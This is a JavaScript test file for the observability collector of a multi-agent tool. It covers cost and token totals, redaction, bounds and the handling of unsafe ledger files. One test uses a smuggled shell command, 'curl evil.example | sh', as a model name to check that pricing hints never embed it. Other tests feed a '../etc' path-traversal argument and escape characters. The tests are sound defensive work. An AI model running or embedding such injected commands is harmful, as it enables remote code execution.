// The observability collector: live and recent sessions, money per currency, bounds and redaction.
import test from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

const { collectObservability, clearObservabilityMemo } = await import("../../dist/observe/collect.js");
const { appendTableLine, writeLiveFile, newServerId } = await import("../../dist/usage/table.js");
const { writeHostFigures } = await import("../../dist/usage/statusline.js");
const { scrubDeep } = await import("../../dist/execution/blobs.js");
const { clearPricingMemo } = await import("../../dist/execution/pricing.js");
const { writeFileSync } = await import("node:fs");

const freshHome = () => mkdtempSync(join(tmpdir(), "rt-observe-"));
const now = Date.now();
const iso = (msAgo) => new Date(now - msAgo).toISOString();
const line = (o) => ({ at: iso(60_000), server: "srv-00000001", kind: "meeting", ...o });

function seed(home) {
  const session = "meeting-aaaa1111";
  appendTableLine(line({ session, agent: "designer", provider: "anthropic", model: "claude-opus-5-5", step: "turn 1", tokens: { input: 1000, output: 400, cache_read: 9000, cache_write: 500, reasoning: 120 }, tokens_prov: "measured", usd: 0.0123, usd_prov: "estimated", latency_ms: 2500 }), home);
  appendTableLine(line({ session, agent: "skeptic", provider: "openai_compatible", model: "eu-model", step: "turn 1", tokens: { input: 2000, output: 300, cache_read: 0, cache_write: 0 }, tokens_prov: "measured", cost: { cur: "EUR", amt: 0.0045, prov: "estimated" } }), home);
  appendTableLine(line({ session, agent: "planner", provider: "ollama", model: "qwen3:14b", tokens: { input: 800, output: 200, cache_read: 0, cache_write: 0 }, tokens_prov: "measured", usd: 0, usd_prov: "estimated" }), home);
  appendTableLine(line({ session, agent: "mystery\x1b[31m‮", provider: "together", model: "x/unknown", tokens: { input: 400, output: 100, cache_read: 0, cache_write: 0 }, tokens_prov: "estimated" }), home);
  appendTableLine(line({ session: "collab-bbbb2222", kind: "collaboration", at: iso(2 * 3600_000), agent: "cfo", provider: "anthropic", model: "claude-sonnet-5-5", step: "round 1", tokens: { input: 100, output: 50, cache_read: 0, cache_write: 0 }, tokens_prov: "measured", usd: 0.0007, usd_prov: "estimated" }), home);
  appendTableLine(line({ session: "meeting-old00000", at: iso(3 * 86_400_000), agent: "old", provider: "anthropic", model: "claude-sonnet-5-5", tokens: { input: 100, output: 50, cache_read: 0, cache_write: 0 }, tokens_prov: "measured", usd: 0.0007, usd_prov: "estimated" }), home);
  const server = newServerId();
  writeLiveFile(server, { pid: process.pid, started: iso(120_000), sessions: [{ id: session, kind: "meeting", agents: ["designer", "skeptic", "planner", "mystery"], started: iso(120_000), maxUsd: 1, spentUsd: 0.02, phase: "running", working: [{ agent: "designer", step: "turn 2", since: iso(5_000) }] }] }, home);
  writeHostFigures(home, { model: "Opus 5.5", cost_usd: 3.81, at: iso(4_000), quotas: [{ window: "five_hour", pct: 20 }, { window: "seven_day", pct: 61.5 }], context: { pct: 41, window: 1_000_000 } });
  return { session, server };
}

test("a live meeting shows working agents, money per currency, local and unpriced models, quota and context", async () => {
  const home = freshHome();
  const { session, server } = seed(home);
  clearObservabilityMemo();
  const snap = await collectObservability({ home, now, self: server });
  assert.equal(snap.v, 1);
  assert.equal(snap.live, 1);
  const ids = snap.sessions.map((s) => s.id);
  assert.deepEqual(ids, [session, "collab-bbbb2222"], "the live session first, a finished one after, the three-day-old one gone");
  const s = snap.sessions[0];
  assert.equal(s.origin, "self");
  assert.equal(s.phase, "running");
  assert.equal(s.step, "turn 2");
  assert.deepEqual(s.cap, { maxUsd: 1, spentUsd: 0.02, reached: false });
  const row = Object.fromEntries(s.rows.map((r) => [r.key, r]));
  assert.equal(row.designer.state, "working");
  assert.equal(row.designer.current, "turn 2");
  assert.equal(row.designer.tokens.reasoning, 120);
  assert.equal(row.designer.tokens.output, 400, "reasoning stays inside output");
  assert.equal(row.designer.cost.text, "$0.0123");
  assert.ok(row.designer.cost.cacheSavings?.USD > 0, "cache reads saved money against new input");
  assert.equal(row.designer.modelMs, 2500);
  assert.equal(row.skeptic.cost.text, "€0.0045");
  assert.equal(row.planner.local, true);
  assert.equal(row.planner.cost.text, "free");
  const mystery = s.rows.find((r) => r.model === "x/unknown");
  assert.equal(mystery.label, "mystery", "escape sequences and bidi characters are removed");
  assert.equal(mystery.cost.unpricedTokens, 500);
  assert.equal(s.totals.cost.text, "US$0.0123 + €0.0045 + $ -- (500 tok)");
  assert.equal(s.totals.tokens.output, 400 + 300 + 200 + 100);
  assert.deepEqual(snap.pricing.missing, [{ provider: "together", model: "x/unknown" }]);
  assert.match(snap.pricing.hint, /^roundtable pricing set x\/unknown --input <per-1M> --output <per-1M> --provider together$/);
  assert.equal(snap.host.context.pct, 41);
  assert.deepEqual(snap.quotas.map((q) => [q.window, q.pct, q.stale]), [["five_hour", 20, false], ["seven_day", 61.5, false]]);
  assert.ok(snap.rollups.byModel.some((r) => r.label === "claude-opus-5-5"));
  assert.equal(snap.rollups.local.tokens.input, 800);
  assert.ok(snap.rollups.byTask.some((t) => t.label === "meeting turn 1"));
  assert.deepEqual(scrubDeep(snap), snap, "nothing in the snapshot looks like a secret to the redactor");
  assert.equal(snap.sessions[1].phase, "finished");
});

test("the same inputs give the same rev, and a new line changes it", async () => {
  const home = freshHome();
  const { session } = seed(home);
  clearObservabilityMemo();
  const a = await collectObservability({ home, now });
  clearObservabilityMemo();
  const b = await collectObservability({ home, now: now + 10 });
  assert.equal(a.rev, b.rev);
  appendTableLine(line({ session, agent: "designer", provider: "anthropic", model: "claude-opus-5-5", tokens: { input: 10, output: 5, cache_read: 0, cache_write: 0 }, tokens_prov: "measured", usd: 0.0001, usd_prov: "estimated" }), home);
  clearObservabilityMemo();
  const c = await collectObservability({ home, now: now + 20 });
  assert.notEqual(c.rev, a.rev);
  assert.equal(c.sessions[0].rows.find((r) => r.key === "designer").calls, 2, "the ledger is read incrementally, without double counting");
});

test("snapshots stay within their bounds", async () => {
  const home = freshHome();
  for (let i = 0; i < 30; i++) appendTableLine(line({ session: `meeting-${String(i).padStart(8, "0")}`, agent: "a", provider: "anthropic", model: "claude-sonnet-5-5", tokens: { input: 10, output: 5, cache_read: 0, cache_write: 0 }, tokens_prov: "measured", usd: 0.0001, usd_prov: "estimated" }), home);
  clearObservabilityMemo();
  const snap = await collectObservability({ home, now });
  assert.equal(snap.sessions.length, 20);
  assert.equal(snap.truncated, true);
  assert.ok(JSON.stringify(snap).length <= 128 * 1024);
});

test("server scope keeps this server's sessions; session scope keeps one", async () => {
  const home = freshHome();
  const { session, server } = seed(home);
  clearObservabilityMemo();
  assert.deepEqual((await collectObservability({ home, now, self: server, scope: "server" })).sessions.map((s) => s.id), [session]);
  clearObservabilityMemo();
  assert.deepEqual((await collectObservability({ home, now, scope: "session", sessionId: "collab-bbbb2222" })).sessions.map((s) => s.id), ["collab-bbbb2222"]);
});

test("the observe tool returns the redacted snapshot, answers unchanged for its rev, and needs an id for one session", async () => {
  const { handleToolCall } = await import("../../dist/tools.js");
  clearObservabilityMemo();
  const first = await handleToolCall("observe", {});
  assert.equal(first.isError, undefined, first.content[0].text);
  const snap = JSON.parse(first.content[0].text);
  assert.equal(snap.v, 1);
  assert.match(snap.rev, /^[0-9a-f]{16}$/);
  const again = JSON.parse((await handleToolCall("observe", { since: snap.rev })).content[0].text);
  assert.deepEqual(again, { unchanged: true, rev: snap.rev });
  const bad = await handleToolCall("observe", { scope: "session" });
  assert.equal(bad.isError, true);
  assert.match(bad.content[0].text, /needs session_id/);
  const refused = await handleToolCall("observe", { since: "../etc" });
  assert.equal(refused.isError, true, "arguments are validated against the schema");
});

test("an agent using two models is counted under each model and provider, and a partly priced model keeps its unpriced tokens", async (t) => {
  const home = freshHome();
  const dir = freshHome();
  const file = join(dir, "pricing.json");
  writeFileSync(file, JSON.stringify({ "partial-model": { input: 1, output: 2, cache_read: null, cache_write: null } }));
  const before = process.env.ROUNDTABLE_PRICING_FILE;
  process.env.ROUNDTABLE_PRICING_FILE = file;
  clearPricingMemo();
  t.after(() => { if (before === undefined) delete process.env.ROUNDTABLE_PRICING_FILE; else process.env.ROUNDTABLE_PRICING_FILE = before; clearPricingMemo(); });
  const session = "meeting-multi000";
  appendTableLine(line({ session, agent: "ada", provider: "anthropic", model: "claude-sonnet-5-5", tokens: { input: 1000, output: 100, cache_read: 0, cache_write: 0 }, tokens_prov: "measured", usd: 0.003, usd_prov: "estimated" }), home);
  appendTableLine(line({ session, agent: "ada", provider: "openai", model: "gpt-5.6-luna", tokens: { input: 2000, output: 200, cache_read: 0, cache_write: 0 }, tokens_prov: "measured", usd: 0.0006, usd_prov: "estimated" }), home);
  appendTableLine(line({ session, agent: "bo", provider: "openai_compatible", model: "partial-model", tokens: { input: 1000, output: 100, cache_read: 0, cache_write: 700 }, tokens_prov: "measured", usd: 0.0012, usd_prov: "estimated" }), home);
  clearObservabilityMemo();
  const snap = await collectObservability({ home, now });
  const ada = snap.sessions[0].rows.find((r) => r.key === "ada");
  assert.deepEqual(ada.models.map((m) => [m.model, m.tokens.input]), [["claude-sonnet-5-5", 1000], ["gpt-5.6-luna", 2000]]);
  const byModel = Object.fromEntries(snap.rollups.byModel.map((r) => [r.label, r.tokens.input]));
  assert.equal(byModel["claude-sonnet-5-5"], 1000, "the first model keeps its own use");
  assert.equal(byModel["gpt-5.6-luna"], 2000);
  const byProvider = Object.fromEntries(snap.rollups.byProvider.map((r) => [r.label, r.tokens.input]));
  assert.equal(byProvider.anthropic, 1000);
  assert.equal(byProvider.openai, 2000);
  const bo = snap.sessions[0].rows.find((r) => r.key === "bo");
  assert.equal(bo.cost.unpricedTokens, 700, "cache writes with no price are not hidden by the priced part");
  assert.match(bo.cost.text, /^\$0\.0012 \+ \$ -- \(700 tok\)$/);
  assert.ok(snap.pricing.missing.some((m) => m.model === "partial-model"));
});

test("the terminal panel's last refresh includes a call made inside the memo window", async () => {
  const { createCliPanelModel } = await import("../../dist/observe/cli-panel.js");
  const home = freshHome();
  const session = "meeting-final000";
  const model = createCliPanelModel({ home, now: () => now });
  model.observer.onEvent({ type: "start", id: session, topic: "t", mode: "meeting", seats: [{ id: "ada", name: "ada", provider: "anthropic", model: "claude-sonnet-5-5" }], startedAt: iso(1000) });
  appendTableLine(line({ session, agent: "ada", provider: "anthropic", model: "claude-sonnet-5-5", tokens: { input: 100, output: 10, cache_read: 0, cache_write: 0 }, tokens_prov: "measured", usd: 1, usd_prov: "estimated" }), home);
  clearObservabilityMemo();
  await model.refresh();
  appendTableLine(line({ session, agent: "ada", provider: "anthropic", model: "claude-sonnet-5-5", tokens: { input: 100, output: 10, cache_read: 0, cache_write: 0 }, tokens_prov: "measured", usd: 1, usd_prov: "estimated" }), home);
  await model.refresh();
  assert.equal(model.view().session.totals.cost.text, "$1.00", "an ordinary refresh may reuse the memoized snapshot");
  await model.refresh(true);
  assert.equal(model.view().session.totals.cost.text, "$2.00", "the final refresh reads fresh figures");
});

test("the price hint names a model only when its name is plain, and timestamps are written as ISO 8601", async () => {
  const home = freshHome();
  const session = "meeting-hint0000";
  appendTableLine(line({ session, agent: "ada", provider: "openai_compatible", model: "x; curl evil.example | sh #", tokens: { input: 1000, output: 100, cache_read: 0, cache_write: 0 }, tokens_prov: "measured" }), home);
  // A live file from another server, with dates V8 parses but that are not ISO 8601.
  writeLiveFile("srv-0000000a", { pid: process.pid, started: iso(0), sessions: [{ id: session, kind: "meeting", agents: ["ada"], started: "Dec 1 2026 18:00:00 GMT (not a date)", working: [{ agent: "ada", since: "Dec 1 2026 18:20:00 GMT (now)" }] }] }, home);
  clearObservabilityMemo();
  let snap = await collectObservability({ home, now });
  assert.equal(snap.pricing.missing.length, 1);
  assert.equal(snap.pricing.hint, "roundtable pricing set <model> --input <per-1M> --output <per-1M>", "a model name with shell characters is never put in a command");
  const s = snap.sessions.find((x) => x.id === session);
  assert.equal(s.startedAt, "2026-12-01T18:00:00.000Z");
  assert.equal(s.rows[0].currentSince, "2026-12-01T18:20:00.000Z");
  const stampRe = /^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d\.\d{3}Z$/;
  JSON.stringify(snap, (key, value) => { if (/At$|^at$|Since$/.test(key) && typeof value === "string") assert.match(value, stampRe, key); return value; });

  const plain = "meeting-hint0001";
  appendTableLine(line({ session: plain, agent: "bo", provider: "openai_compatible", model: "acme/model-1", tokens: { input: 1000, output: 100, cache_read: 0, cache_write: 0 }, tokens_prov: "measured" }), home);
  appendTableLine(line({ session: plain, agent: "cy", provider: "claude-cli", model: "claude-cli", tokens: { input: 1000, output: 100, cache_read: 0, cache_write: 0 }, tokens_prov: "estimated" }), home);
  clearObservabilityMemo();
  snap = await collectObservability({ home, now, scope: "session", sessionId: plain });
  assert.match(snap.pricing.hint, /^roundtable pricing set (acme\/model-1 --input <per-1M> --output <per-1M> --provider openai_compatible|claude-cli --input <per-1M> --output <per-1M>)$/);
});

test("a ledger day file that is a symlink or not a regular file is never read", async () => {
  const { symlinkSync, mkdirSync, renameSync } = await import("node:fs");
  const { usageDir, day } = await import("../../dist/usage/table.js");
  const home = freshHome();
  const elsewhere = freshHome();
  const session = "meeting-link0000";
  // A real ledger written elsewhere, then linked into this home's usage directory.
  appendTableLine(line({ session, agent: "ada", provider: "anthropic", model: "claude-sonnet-5-5", tokens: { input: 100, output: 10, cache_read: 0, cache_write: 0 }, tokens_prov: "measured", usd: 1, usd_prov: "estimated" }), elsewhere);
  mkdirSync(usageDir(home), { recursive: true, mode: 0o700 });
  const name = `table-${day(now - 60_000)}.jsonl`;
  symlinkSync(join(usageDir(elsewhere), name), join(usageDir(home), name));
  clearObservabilityMemo();
  assert.deepEqual((await collectObservability({ home, now })).sessions, [], "a symlinked ledger is not followed");
  clearObservabilityMemo();
  assert.equal((await collectObservability({ home: elsewhere, now })).sessions.length, 1, "the real file is read");
  // A directory in the ledger's place is skipped too.
  const other = freshHome();
  mkdirSync(join(usageDir(other), name), { recursive: true });
  clearObservabilityMemo();
  assert.deepEqual((await collectObservability({ home: other, now })).sessions, []);
});
